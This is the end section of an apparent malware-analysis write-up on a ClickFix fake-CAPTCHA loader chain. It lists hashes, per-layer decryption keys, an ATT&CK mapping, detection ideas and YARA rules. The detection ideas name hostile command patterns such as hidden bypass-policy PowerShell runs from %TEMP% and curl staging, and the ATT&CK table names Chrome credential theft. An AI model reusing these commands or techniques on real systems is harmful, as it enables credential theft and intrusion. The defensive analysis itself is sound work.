| **Final payload**                  | 500,736   | `4853744d86791446685bf0506910eb7cf8db9e4f4a3a28216b5d489710edf267` |
| ABE shellcode (decrypted)          | 6,640     | `c318d3e2460fe620db1b618a50067336ec5af3657f3e15fe6b07654cfaed236d` |
| x64 loader stub (decrypted)        | 3,024     | `651d76e1a1e36b273fa5cf9226daca09faf117d55a1dc3649540023ba5c35931` |
| x86 loader shellcode (decrypted)   | 2,505     | `3a4881fb217a1b3931e3195ab049100298d90499db9e1975e702374252887eb7` |

Final payload: MD5 `ba7212bb98131c3c27ee3d95f4481174`, imphash `0d510bb2bec6e3064190bb36b9ec0ba7`.
Stage 4: imphash `791251b8bef78a001e6f932df4ccc24b`.

### Keys

| Layer           | Algorithm               | Key                                                                | IV / notes                                                        |
|-----------------|-------------------------|--------------------------------------------------------------------|-------------------------------------------------------------------|
| 2 → 3           | AES-256-CBC             | `vI3tPnPbOaVgwSLaZ0Z/4owKRn0dvBJvTBLoqc5Va6I=` (b64)               | First 16 B of file                                                |
| 3 → 4           | XTEA, 32 rounds         | `9d7fd4d626204611244d0552415b6ea3`                                 | Data at stub+0xE50                                                |
| 4 → 5           | AES-256-CBC (CryptoAPI) | `c8546ca8bc45f5a2347ea9ed755bc8de42a343d55389a62b68829b49663912f8` | `b9ecb326b9f2881ae564abac221a4e65`; output reversed, padding kept |
| 5 → 6           | AES-256-CBC + reverse   | `79e9642c51f5dced9d7a554c880c01b2028b16ba2977267aa46c18cd11008788` | `26f2a0e3277fd586f77e190d5eb41f15`                                |
| C2 traffic      | RC4 + Base64            | `10dda87d124c6c60368b7b814dad0279c3c7f03e86d58df8d9458523b24ea1`   |                                                                   |
| ABE shellcode   | Custom Feistel          | `01579a9a8e53e206465e9fc8745625b2`                                 |                                                                   |
| x64 loader stub | Custom Feistel          | `3133771047b194fbaec6681cc96f4a43`                                 |                                                                   |

## MITRE ATT&CK

| Technique                                                                       | ID                                | Where                                                |
|---------------------------------------------------------------------------------|-----------------------------------|------------------------------------------------------|
| User Execution: Malicious Copy and Paste                                        | T1204.004                         | Fake CAPTCHA                                         |
| Windows Command Shell / PowerShell                                              | T1059.003 / .001                  | Stages 0–2, payload tasks                            |
| Ingress Tool Transfer                                                           | T1105                             | curl, WebClient                                      |
| Obfuscated Files or Information; Encrypted/Encoded File; Dynamic API Resolution | T1027, .013, .007                 | All stages                                           |
| Deobfuscate/Decode                                                              | T1140                             | Every layer                                          |
| Reflective Code Loading                                                         | T1620                             | Stages 2–5                                           |
| Hidden Window                                                                   | T1564.003                         | `-w h`, `ShowWindow`                                 |
| Masquerading                                                                    | T1036                             | Fake Cloudflare UI, fake version info, decoy imports |
| Virtualization/Sandbox Evasion                                                  | T1497                             | Hosting-ASN check, CPU burn                          |
| Impair Defenses: Disable or Modify Tools                                        | T1562.001                         | AMSI bypass (inferred from strings)                  |
| Process Injection                                                               | T1055                             | explorer / RuntimeBroker / Chrome (inferred)         |
| Parent PID Spoofing                                                             | T1134.004                         | ProcThreadAttribute APIs (inferred)                  |
| Credentials from Web Browsers                                                   | T1555.003                         | Chrome `Local State`, ABE bypass                     |
| Registry Run Keys                                                               | T1547.001                         | RunOnce                                              |
| System Signed Binary Proxy Execution: Msiexec                                   | T1218.007                         | `msiexec /i`                                         |
| Web Protocols / Standard Encoding / Symmetric Crypto                            | T1071.001 / T1132.001 / T1573.001 | HTTPS + Base64 + RC4                                 |

## Detection ideas

- **RunMRU:** Run-dialog history containing `curl`, `powershell`, `%tmp%` or a 9–10 digit decimal IP.
- **Process tree:** `explorer.exe → cmd.exe → curl.exe` writing to `%TEMP%`, then `powershell.exe -w h -nop -ep bypass -File %TEMP%\*.ps1`.
- **Script Block Logging (4104):** `Add-Type` with `VirtualAlloc` + `CreateThread`; `Aes]::Create()` next to `DownloadData`; class `TR1991`.
- **Network:** PowerShell hitting a bare IP on :80; a non-browser process requesting `ipinfo.io/what-is-my-ip`; POSTs to `*/nfront.php`.
- **Chrome:** a non-Chrome process creating a named pipe that `chrome.exe` connects to; COM activation of the elevation service from an injected thread.
- **YARA hunting leads.** The byte strings are taken from these samples, and I haven't tested either rule against anything else, so treat them as a starting point.

```yara
rule ClickFix_XTEA_PE_Loader_Stub
{
    strings:
        $entry = { EB 15 50 E8 0A 00 00 00 48 83 E8 08 48 01 04 24 58 C3 48 8B 04 24 C3 }
        $k32   = { 02 9F E6 6A }   // crc32("kernel32.dll")
        $ntdll = { 40 5E C0 84 }   // crc32("ntdll.dll")
        $delta = { B9 79 37 9E }   // XTEA delta
    condition:
        $entry at 0 and 2 of ($k32, $ntdll, $delta)
}

rule ClickFix_Stage6_Payload_Keys
{
    meta:
        description = "Final payload: plaintext RC4 keys in .data (C2 traffic, Chrome and C2 string tables)"
    strings:
        $c2_rc4  = { 10 DD A8 7D 12 4C 6C 60 36 8B 7B 81 4D AD 02 79 C3 C7 F0 3E 86 D5 8D F8 D9 45 85 23 B2 4E A1 }
        $tbl_k1  = { 44 01 CF 6F A8 A1 AE D1 19 74 F2 21 6B 0B 2E 81 }
        $tbl_k2  = { B6 E5 14 4A 2C 2A F2 4A FA 63 58 BD 42 8E 4B 82 }
        $tbl_k3  = { 25 8A F1 66 30 61 F8 70 02 04 76 5C 01 14 A9 B4 }
    condition:
        uint16(0) == 0x5A4D and 2 of them
}
```

## Lessons learned

1. **Check what you're looking at before you reverse it.** Twice in this chain "impossible obfuscation" turned out to be something way simpler, AES ciphertext in IDA and a whole memory image stored backwards. Both times the fix was checking the structure instead of staring harder: entropy, size vs block size, and whether the epilogues make more sense backwards.
2. **Don't trust negative results.** "No crypto constants found" made me think it's some custom cipher, and it was just standard AES in a reversed image.
3. **Hook where the secrets go into an API.** The emulator crashed on an anti-emulation fault and it didn't matter at all, because the key had already gone through `CryptImportKey`.
4. **Decoy imports are cheap and they work.** 296 imports that never run make any verdict based on imports useless. Cross-references into the encrypted data were way more useful than the import table.
5. **Sandboxes would've said "benign".** The hosting-ASN check, the CPU-burn loops and the deliberate fault are all aimed at automated analysis.
6. **Small stuff in your environment breaks your analysis.** `curl` vs `curl.exe`, tokens that expire, and a download that got cut off without me noticing. The first two looked like "the server is down", the last one I only caught at the very end.
7. **Defence still has easy wins.** Every layer started with someone pasting a command into Win+R. Run-dialog monitoring, Script Block Logging, or just teaching people that *no real CAPTCHA ever asks you to open Run* would have stopped this at step one.

## Appendix: reproduce it

The full static unpacker for Stage 6 (`unpack_stage6.py`), the RC4/table/Feistel string decoders and the cross-reference script are about 300 lines of Python using `pefile`, `capstone` and `cryptography`. Run them against the hashes above and they reproduce every artifact in this post without executing any of it.
